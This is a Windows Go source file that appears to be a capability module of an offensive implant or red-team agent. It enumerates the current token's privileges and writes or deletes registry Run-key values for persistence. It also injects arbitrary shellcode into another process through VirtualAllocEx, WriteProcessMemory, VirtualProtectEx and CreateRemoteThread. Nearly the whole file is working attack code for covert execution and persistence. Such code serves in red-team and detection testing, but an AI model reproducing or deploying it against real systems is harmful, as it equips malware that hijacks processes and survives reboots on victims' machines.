//go:build windows

package main

import (
	"context"
	"encoding/binary"
	"errors"
	"fmt"
	"runtime"
	"sort"
	"strings"
	"syscall"
	"time"
	"unsafe"

	"golang.org/x/sys/windows"
	"golang.org/x/sys/windows/registry"
)

var (
	advapiM8                 = syscall.NewLazyDLL("advapi32.dll")
	procLookupPrivilegeNameW = advapiM8.NewProc("LookupPrivilegeNameW")
	kernel32M8               = syscall.NewLazyDLL("kernel32.dll")
	procVirtualAllocExM8     = kernel32M8.NewProc("VirtualAllocEx")
	procCreateRemoteThreadM8 = kernel32M8.NewProc("CreateRemoteThread")
	procGetExitCodeThreadM8  = kernel32M8.NewProc("GetExitCodeThread")
	procVirtualFreeExM8      = kernel32M8.NewProc("VirtualFreeEx")
)

func tokenPrivileges(tok windows.Token) (all []string, enabled []string) {
	var needed uint32
	_ = windows.GetTokenInformation(tok, windows.TokenPrivileges, nil, 0, &needed)
	if needed == 0 {
		return nil, nil
	}
	buf := make([]byte, needed)
	if err := windows.GetTokenInformation(tok, windows.TokenPrivileges, &buf[0], needed, &needed); err != nil {
		return nil, nil
	}
	if len(buf) < 4 {
		return nil, nil
	}
	count := binary.LittleEndian.Uint32(buf[:4])
	const entrySize = 12
	for i := 0; i < int(count); i++ {
		off := 4 + i*entrySize
		if off+entrySize > len(buf) {
			break
		}
		luid := windows.LUID{
			LowPart:  binary.LittleEndian.Uint32(buf[off : off+4]),
			HighPart: int32(binary.LittleEndian.Uint32(buf[off+4 : off+8])),
		}
		attrs := binary.LittleEndian.Uint32(buf[off+8 : off+12])
		nameBuf := make([]uint16, 256)
		size := uint32(len(nameBuf))
		r, _, _ := procLookupPrivilegeNameW.Call(0,
			uintptr(unsafe.Pointer(&luid)),
			uintptr(unsafe.Pointer(&nameBuf[0])),
			uintptr(unsafe.Pointer(&size)))
		if r == 0 || size == 0 {
			continue
		}
		name := syscall.UTF16ToString(nameBuf[:size])
		if name == "" {
			continue
		}
		all = append(all, name)
		if attrs&0x00000002 != 0 { // SE_PRIVILEGE_ENABLED
			enabled = append(enabled, name)
		}
	}
	sort.Strings(all)
	sort.Strings(enabled)
	return all, enabled
}

func tokenEnumPlatform(ctx context.Context) (capabilityResult, error) {
	if err := ctx.Err(); err != nil {
		return capabilityResult{}, err
	}
	tok := windows.GetCurrentProcessToken()
	elevated := tok.IsElevated()
	userSID := ""
	if tu, err := tok.GetTokenUser(); err == nil && tu != nil && tu.User.Sid != nil {
		userSID = tu.User.Sid.String()
	}
	restricted, _ := tok.IsRestricted()
	groupCount := 0
	if tg, err := tok.GetTokenGroups(); err == nil && tg != nil {
		groupCount = int(tg.GroupCount)
	}
	privs, enabled := tokenPrivileges(tok)
	if err := ctx.Err(); err != nil {
		return capabilityResult{}, err
	}
	out := map[string]any{
		"supported":          true,
		"os":                 runtime.GOOS,
		"elevated":           elevated,
		"user_sid":           userSID,
		"restricted":         restricted,
		"group_count":        groupCount,
		"privilege_count":    len(privs),
		"privileges":         privs,
		"enabled_privileges": enabled,
	}
	if tu, err := tok.GetTokenUser(); err == nil && tu != nil && tu.User.Sid != nil {
		if account, domain, _, lerr := tu.User.Sid.LookupAccount(""); lerr == nil {
			out["account"] = account
			out["domain"] = domain
		}
	}
	return bytesPayloadResult("token_enum", out)
}

func splitRegistryPath(raw string) (registry.Key, string, string, error) {
	trimmed := strings.TrimSpace(raw)
	upper := strings.ToUpper(trimmed)
	var rootName, rest string
	switch {
	case strings.HasPrefix(upper, `HKLM\`):
		rootName, rest = "HKLM", trimmed[5:]
	case strings.HasPrefix(upper, `HKCU\`):
		rootName, rest = "HKCU", trimmed[5:]
	case strings.HasPrefix(upper, `HKEY_LOCAL_MACHINE\`):
		rootName, rest = "HKLM", trimmed[19:]
	case strings.HasPrefix(upper, `HKEY_CURRENT_USER\`):
		rootName, rest = "HKCU", trimmed[18:]
	default:
		return 0, "", "", fmt.Errorf("%w: run_key path must start with HKLM\\ or HKCU\\", errInvalidParams)
	}
	rest = strings.TrimLeft(rest, `\`)
	if rest == "" {
		return 0, "", "", fmt.Errorf("%w: run_key path is missing a subkey", errInvalidParams)
	}
	var root registry.Key
	switch rootName {
	case "HKLM":
		root = registry.LOCAL_MACHINE
	case "HKCU":
		root = registry.CURRENT_USER
	default:
		return 0, "", "", fmt.Errorf("%w: unsupported registry hive", errInvalidParams)
	}
	return root, rest, rootName, nil
}

func persistRegistrySet(ctx context.Context, name, path, command string) (map[string]any, error) {
	if err := ctx.Err(); err != nil {
		return nil, err
	}
	root, subkey, hiveName, err := splitRegistryPath(path)
	if err != nil {
		return nil, err
	}
	k, _, err := registry.CreateKey(root, subkey, registry.SET_VALUE|registry.QUERY_VALUE)
	if err != nil {
		return nil, err
	}
	defer k.Close()
	if err := k.SetStringValue(name, command); err != nil {
		return nil, err
	}
	if err := ctx.Err(); err != nil {
		return nil, err
	}
	return map[string]any{"hive": hiveName, "subkey": subkey}, nil
}

func persistRegistryDelete(ctx context.Context, name, path string) (map[string]any, error) {
	if err := ctx.Err(); err != nil {
		return nil, err
	}
	root, subkey, hiveName, err := splitRegistryPath(path)
	if err != nil {
		return nil, err
	}
	k, err := registry.OpenKey(root, subkey, registry.SET_VALUE|registry.QUERY_VALUE)
	if errors.Is(err, registry.ErrNotExist) {
		return map[string]any{"hive": hiveName, "subkey": subkey, "existed": false, "removed": false}, nil
	}
	if err != nil {
		return nil, err
	}
	defer k.Close()
	err = k.DeleteValue(name)
	if errors.Is(err, registry.ErrNotExist) {
		return map[string]any{"hive": hiveName, "subkey": subkey, "existed": false, "removed": false}, nil
	}
	if err != nil {
		return nil, err
	}
	if err := ctx.Err(); err != nil {
		return nil, err
	}
	return map[string]any{"hive": hiveName, "subkey": subkey, "existed": true, "removed": true}, nil
}

const (
	m8ProcessCreateThread     = 0x0002
	m8ProcessVMOperation      = 0x0008
	m8ProcessVMRead           = 0x0010
	m8ProcessVMWrite          = 0x0020
	m8ProcessQueryInformation = 0x0400
	m8MemCommit               = 0x1000
	m8MemReserve              = 0x2000
	m8MemRelease              = 0x8000
	m8PageReadWrite           = 0x04
	m8PageExecuteRead         = 0x20
	m8WaitObject0             = 0x00000000
	m8WaitTimeout             = 0x00000102
)

func injectPlatform(ctx context.Context, pid uint32, shellcode []byte, timeout time.Duration) (capabilityResult, error) {
	if len(shellcode) == 0 {
		return capabilityResult{}, fmt.Errorf("%w: empty shellcode", errInvalidParams)
	}
	procHandle, err := windows.OpenProcess(m8ProcessCreateThread|m8ProcessVMOperation|
		m8ProcessVMRead|m8ProcessVMWrite|m8ProcessQueryInformation, false, pid)
	if err != nil {
		return capabilityResult{}, fmt.Errorf("inject: OpenProcess(%d): %w", pid, err)
	}
	defer windows.CloseHandle(procHandle)

	addr, _, allocErr := procVirtualAllocExM8.Call(uintptr(procHandle), 0,
		uintptr(len(shellcode)), m8MemCommit|m8MemReserve, m8PageReadWrite)
	if addr == 0 {
		return capabilityResult{}, fmt.Errorf("inject: VirtualAllocEx failed: %v", allocErr)
	}
	freed := false
	defer func() {
		if !freed {
			procVirtualFreeExM8.Call(uintptr(procHandle), addr, 0, m8MemRelease)
		}
	}()
	var written uintptr
	if err := windows.WriteProcessMemory(procHandle, addr, &shellcode[0], uintptr(len(shellcode)), &written); err != nil {
		return capabilityResult{}, fmt.Errorf("inject: WriteProcessMemory: %w", err)
	}
	if int(written) != len(shellcode) {
		return capabilityResult{}, fmt.Errorf("inject: short write %d/%d", written, len(shellcode))
	}
	var oldProtect uint32
	if err := windows.VirtualProtectEx(procHandle, addr, uintptr(len(shellcode)), m8PageExecuteRead, &oldProtect); err != nil {
		return capabilityResult{}, fmt.Errorf("inject: VirtualProtectEx: %w", err)
	}
	var tid uint32
	threadHandleRaw, _, threadErr := procCreateRemoteThreadM8.Call(uintptr(procHandle), 0, 0, addr, 0, 0, uintptr(unsafe.Pointer(&tid)))
	if threadHandleRaw == 0 {
		return capabilityResult{}, fmt.Errorf("inject: CreateRemoteThread failed: %v", threadErr)
	}
	threadHandle := windows.Handle(threadHandleRaw)
	defer windows.CloseHandle(threadHandle)

	deadline := time.Now().Add(timeout)
	for {
		if err := ctx.Err(); err != nil {
			return capabilityResult{}, err
		}
		remaining := time.Until(deadline)
		if remaining <= 0 {
			return capabilityResult{}, fmt.Errorf("inject: timed out waiting for remote thread in pid %d", pid)
		}
		slice := uint32(20)
		if ms := remaining.Milliseconds(); ms < 20 {
			slice = 1
		}
		ev, err := windows.WaitForSingleObject(threadHandle, slice)
		if err != nil {
			return capabilityResult{}, fmt.Errorf("inject: WaitForSingleObject: %w", err)
		}
		if ev == m8WaitObject0 {
			break
		}
		if ev == m8WaitTimeout {
			continue
		}
		return capabilityResult{}, fmt.Errorf("inject: unexpected wait result %#x", ev)
	}
	var exitCode uint32
	r1, _, exitErr := procGetExitCodeThreadM8.Call(threadHandleRaw, uintptr(unsafe.Pointer(&exitCode)))
	if r1 == 0 {
		return capabilityResult{}, fmt.Errorf("inject: GetExitCodeThread failed: %v", exitErr)
	}
	// The thread has exited; release the remote buffer now.
	freed = true
	procVirtualFreeExM8.Call(uintptr(procHandle), addr, 0, m8MemRelease)
	if err := ctx.Err(); err != nil {
		return capabilityResult{}, err
	}
	return bytesPayloadResult("inject", map[string]any{
		"supported":       true,
		"os":              "windows",
		"pid":             pid,
		"thread_id":       tid,
		"exit_code":       exitCode,
		"shellcode_bytes": len(shellcode),
		"bytes_written":   int(written),
		"allocated":       true,
		"executed":        true,
	})
}
